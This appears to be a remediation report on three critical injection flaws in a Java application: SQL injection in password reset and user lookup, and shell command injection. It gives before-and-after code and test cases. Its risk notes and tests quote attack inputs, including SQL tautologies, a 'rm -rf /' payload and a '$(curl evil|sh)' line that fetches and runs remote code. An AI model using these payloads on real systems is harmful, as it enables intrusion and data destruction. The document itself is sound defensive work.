# Security Vulnerability Fixes Applied

## Summary
This run fixed the top 3 CRITICAL issues from `security-summary.json`:

| # | Issue | CWE | File |
|---|-------|-----|------|
| 1 | SQL Injection in `AuthService.resetPassword` (reachable unauthenticated via `UserController.handlePasswordReset`) | CWE-89 | `src/main/java/com/example/service/AuthService.java` |
| 2 | SQL Injection in `UserRepository` (`findById`, `searchByName`, `deleteUser`, `findAllSorted`) | CWE-89 | `src/main/java/com/example/repository/UserRepository.java` |
| 3 | OS Command Injection via `/bin/sh -c` in `CommandService.runShellCommand` | CWE-78 | `src/main/java/com/example/service/CommandService.java` |

The changed files compile with `javac --release 11`.

## Detailed Fixes

### 1. SQL Injection in AuthService.resetPassword
**Risk:** The unauthenticated `token` and `password` request parameters were concatenated into an `UPDATE`. A token of `' OR '1'='1` reset every user's password, which meant full account takeover.

**Before:**
```java
String query = "UPDATE users SET password = '" + newPassword +
              "' WHERE reset_token = '" + token + "'";
Statement stmt = conn.createStatement();
stmt.executeUpdate(query);
```

**After:**
```java
if (token == null || token.trim().isEmpty() || newPassword == null) {
    return;
}
try (Connection conn = getConnection();
     PreparedStatement stmt = conn.prepareStatement(
         "UPDATE users SET password = ? WHERE reset_token = ?")) {
    stmt.setString(1, newPassword);
    stmt.setString(2, token);
    stmt.executeUpdate();
}
```
- Both values are now bound parameters.
- A missing or blank token is ignored, so it can never match rows with an empty `reset_token`. The method returns silently to keep its existing no-exception contract.
- The connection and statement are now closed with try-with-resources.

### 2. SQL Injection in UserRepository (4 methods)
**Risk:** Attackers could read any row, including the password column, through UNION payloads. `deleteUser` (unquoted numeric context, `1 OR 1=1`) could wipe the table. `ORDER BY` injection allowed blind data extraction.

**Before (representative):**
```java
String query = "SELECT * FROM users WHERE id = '" + userId + "'";
Statement stmt = connection.createStatement();
ResultSet rs = stmt.executeQuery(query);
...
String query = "SELECT * FROM users ORDER BY " + sortColumn;
```

**After:**
```java
// findById / deleteUser
PreparedStatement stmt = connection.prepareStatement("SELECT * FROM users WHERE id = ?");
stmt.setString(1, userId);

// searchByName
PreparedStatement stmt = connection.prepareStatement("SELECT * FROM users WHERE name LIKE ?");
stmt.setString(1, "%" + name + "%");

// findAllSorted - identifiers can't be bound, so use an allow-list
private static final Set<String> SORTABLE_COLUMNS = Set.of("id", "name", "email");
if (sortColumn == null || !SORTABLE_COLUMNS.contains(sortColumn)) {
    throw new IllegalArgumentException("Invalid sort column: " + sortColumn);
}
```
- `findById`, `searchByName` and `deleteUser` use `PreparedStatement` with bound parameters.
- `findAllSorted` accepts only `id`, `name` or `email` and rejects anything else with `IllegalArgumentException`.
- Statements and result sets now use try-with-resources so they no longer leak.

### 3. OS Command Injection in CommandService.runShellCommand
**Risk:** User input was passed to `/bin/sh -c "echo " + input`. Input such as `; rm -rf /` or `$(curl evil|sh)` gave remote code execution.

**Before:**
```java
String[] cmd = {"/bin/sh", "-c", "echo " + userInput};
Process process = Runtime.getRuntime().exec(cmd);
// ...read stdout...
```

**After:**
```java
if (userInput == null) {
    return "\n";
}
return userInput + "\n";
```
- The method only echoed its input, so it now returns the text directly and starts no shell or process. Shell metacharacters stay as literal text.
- Behavior difference: the shell used to collapse runs of whitespace and expand variables and globs. That no longer happens, which is intended.

## Testing Recommendations
1. **resetPassword:** call it with `token = "' OR '1'='1"` and check that no rows are updated. Check that a valid token still updates only the matching user. Check that a null or blank token updates nothing.
2. **UserRepository:**
   - `findById("1' OR '1'='1")` should return `null`.
   - `searchByName("x' UNION SELECT ...")` should return no rows and raise no SQL error.
   - `deleteUser("1 OR 1=1")` should delete nothing.
   - `findAllSorted("name")` should work.
   - `findAllSorted("(SELECT password FROM users LIMIT 1)")` should throw `IllegalArgumentException`.
3. **runShellCommand:** `runShellCommand("hello; touch /tmp/pwned")` should return the literal string plus a newline, and `/tmp/pwned` should not be created.
4. Run `mvn compile` / `mvn test` in CI to confirm the build passes.

## Remaining Work (not addressed in this run)
- SQL Injection in `AuthService.createUser` and `AuthService.getUserRole`, and in `PaymentService.processPayment`
- Insecure Deserialization in `SerializationService.receiveObject` and `loadObject`
- Path Traversal in `FileService.writeFile`
- XXE in `XmlService`
- Argument Injection in `CommandService.pingHost` and `compressFile`
- Hardcoded credentials (`AuthService`, `DatabaseConfig`) and weak crypto (`CryptoUtil`)
